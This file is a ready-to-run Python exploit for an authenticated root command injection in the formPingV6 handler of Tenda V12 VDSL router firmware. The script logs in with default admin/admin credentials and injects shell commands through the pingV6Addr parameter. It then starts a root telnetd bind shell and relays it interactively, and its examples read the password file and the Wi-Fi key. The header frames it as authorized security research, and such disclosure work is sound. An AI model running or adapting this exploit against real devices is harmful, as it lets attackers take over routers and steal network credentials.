#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Tenda V12 (AC1200 VDSL) V56.1.1.11 -- formPingV6 command injection (VULN-01)
============================================================================
FOR AUTHORIZED SECURITY RESEARCH ONLY. Use only on devices you own / may test.

Authenticated OS command injection (default creds admin/admin). The `pingV6Addr`
POST parameter flows, unvalidated, into a shell command:

    snprintf(buf, 0x200, "ping6 -c 4 %s > /tmp/ping6.tmp 2>&1", pingV6Addr);
    va_cmd("/bin/sh", "-c", buf);          // /bin/sh -c "... <pingV6Addr> ..."

`boa` runs as root, so injected commands run as root. No dependencies (stdlib only).

Usage:
  python3 formpingv6_rce.py -t 192.168.1.1                     # interactive root shell
  python3 formpingv6_rce.py -t 192.168.1.1 -c "cat /var/passwd"
  python3 formpingv6_rce.py -t 192.168.1.1 -c "flash get WLAN_WPA_PSK"

Notes for this busybox/Realtek device:
  * root proof:  cat /proc/self/status | grep -i uid   (Uid: 0 = root)
  * `id` is shadowed by /etc/scripts/id ; `uname` needs `busybox uname -a`
"""

import argparse
import base64
import re
import select
import socket
import ssl
import sys
import time
from urllib.parse import quote

C = {"g": "\033[92m", "r": "\033[91m", "y": "\033[93m", "b": "\033[94m", "d": "\033[0m"}
def log(t, m):
    print("%s[%s]%s %s" % (C.get({"+": "g", "-": "r", "!": "y", "*": "b"}.get(t, "d"), ""), t, C["d"], m))


class Http:
    """Raw HTTP/1.0 client. Boa 0.93.15 does NOT parse POST bodies over HTTP/1.1."""

    def __init__(self, host, port=80, tls=False, creds=("admin", "admin"), timeout=8):
        self.host, self.port, self.tls, self.creds, self.timeout = host, port, tls, creds, timeout

    def _req(self, method, path, body=None):
        if isinstance(body, str):
            body = body.encode()
        h = "%s %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n" % (method, path, self.host)
        h += "Authorization: Basic %s\r\n" % base64.b64encode(("%s:%s" % self.creds).encode()).decode()
        if body is not None:
            h += "Content-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n" % len(body)
        h += "\r\n"
        s = socket.create_connection((self.host, self.port), timeout=self.timeout)
        if self.tls:
            s = ssl._create_unverified_context().wrap_socket(s, server_hostname=self.host)
        try:
            s.sendall(h.encode() + (body or b""))
            resp = b""
            while len(resp) < 262144:
                try:
                    chunk = s.recv(4096)
                except socket.timeout:
                    break
                if not chunk:
                    break
                resp += chunk
        finally:
            s.close()
        return resp

    def get(self, path):        return self._req("GET", path)
    def post(self, path, body): return self._req("POST", path, body)


def status(resp):
    return resp.split(b"\r\n", 1)[0].decode(errors="replace")


def login(http):
    body = "username=%s&password=%s&timezone=0&dst_enabled=OFF&save=Login" % (
        quote(http.creds[0]), quote(http.creds[1]))
    resp = http.post("/boaform/admin/formLogin", body)
    log("*", "Login %s/%s: %s" % (http.creds[0], http.creds[1], status(resp)))
    return b"301" in resp[:20] or b"302" in resp[:20] or b"Location" in resp


def inject(http, cmd):
    """
    formPingV6 injection. CMD output is captured into /tmp/ping6.tmp (the file the
    handler echoes back) by wrapping it so its stdout/stderr replace the template's
    own redirect, and returned as text:
        ping6 -c 4 ; { CMD ; } > /tmp/ping6.tmp 2>&1 # ...
    """
    payload = "pingV6Addr=%s&submit-url=/ping.asp" % quote(
        "; { %s ; } > /tmp/ping6.tmp 2>&1 #" % cmd, safe="")
    resp = http.post("/boaform/formPingV6", payload)
    body = resp.split(b"\r\n\r\n", 1)[-1]
    spans = re.findall(rb"<span>(.*?)</span>", body, re.S)
    return "\n".join(s.decode(errors="replace") for s in spans).rstrip("\n")


def confirm_root(http):
    out = inject(http, "cat /proc/self/status 2>/dev/null | grep -i '^Uid'")
    if "Uid" in out:
        uid = out.split()[1] if len(out.split()) > 1 else "?"
        tag = C["g"] + "ROOT" + C["d"] if uid == "0" else "uid=" + uid
        log("+", "Command injection OK -> %s  (%s)" % (tag, out.strip()))
    else:
        log("!", "Injection sent but no captured output; device shell may differ.")


def raw_relay(sock):
    sock.setblocking(False)
    while True:
        try:
            r, _, _ = select.select([sys.stdin, sock], [], [])
        except (KeyboardInterrupt, OSError):
            break
        if sock in r:
            try:
                data = sock.recv(4096)
            except (BlockingIOError, ssl.SSLWantReadError):
                continue
            except OSError:
                break
            if not data:
                log("-", "Shell closed by remote."); break
            data = data.replace(b"\xff\xfd\x01", b"").replace(b"\xff\xfb\x01", b"")
            sys.stdout.write(data.decode(errors="replace")); sys.stdout.flush()
        if sys.stdin in r:
            line = sys.stdin.readline()
            if not line:
                break
            try:
                sock.sendall(line.encode())
            except OSError:
                break


def http_shell(http):
    log("*", "HTTP-tunneled shell (each line runs via the injection). Type 'exit' to quit.")
    while True:
        try:
            cmd = input(C["g"] + "tenda-root# " + C["d"])
        except (EOFError, KeyboardInterrupt):
            print(); break
        if cmd.strip() in ("exit", "quit"):
            break
        if cmd.strip():
            print(inject(http, cmd))


def main():
    ap = argparse.ArgumentParser(
        description="Tenda V12 V56.1.1.11 formPingV6 command injection -> root (authorized testing only)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="examples:\n"
               "  %(prog)s -t 192.168.1.1\n"
               "  %(prog)s -t 192.168.1.1 -c \"cat /proc/self/status\"\n"
               "  %(prog)s -t 192.168.1.1 -c \"flash get WLAN_WPA_PSK\"")
    ap.add_argument("-t", "--target", required=True, help="target IP/host")
    ap.add_argument("-p", "--port", type=int, default=80, help="web port (default 80)")
    ap.add_argument("--tls", action="store_true", help="use HTTPS")
    ap.add_argument("-u", "--user", default="admin")
    ap.add_argument("-P", "--password", default="admin")
    ap.add_argument("-c", "--cmd", help="run a single command and print output (else: interactive shell)")
    ap.add_argument("--shell-port", type=int, default=9999, help="telnetd port for the interactive shell")
    ap.add_argument("--no-login", action="store_true", help="skip formLogin (if already authorized)")
    a = ap.parse_args()

    http = Http(a.target, a.port, a.tls, creds=(a.user, a.password))
    log("*", "Target http%s://%s:%d  (Tenda V12 / boa runs as root)" % ("s" if a.tls else "", a.target, a.port))
    try:
        if not a.no_login:
            login(http)
        if a.cmd is not None:
            print(inject(http, a.cmd))
            return 0
        # interactive: confirm, start telnetd, auto-connect, fall back to HTTP shell
        confirm_root(http)
        log("*", "Starting root telnetd on port %d ..." % a.shell_port)
        inject(http, "telnetd -l /bin/sh -p %d" % a.shell_port)
        time.sleep(1.0)
        try:
            s = socket.create_connection((a.target, a.shell_port), timeout=5)
            log("+", "Connected to root shell on %s:%d:" % (a.target, a.shell_port))
            log("*", "  (no prompt is normal for `telnetd -l /bin/sh`; try `cat /proc/self/status`)")
            print("-" * 60)
            s.sendall(b"cat /proc/version 2>/dev/null; echo READY\n")
            raw_relay(s); s.close()
        except OSError:
            log("!", "Telnet port %d unreachable. Falling back to HTTP shell." % a.shell_port)
            http_shell(http)
        return 0
    except KeyboardInterrupt:
        print(); return 130
    except OSError as e:
        log("-", "Network error: %s (target reachable? correct IP/port?)" % e); return 1


if __name__ == "__main__":
    sys.exit(main())
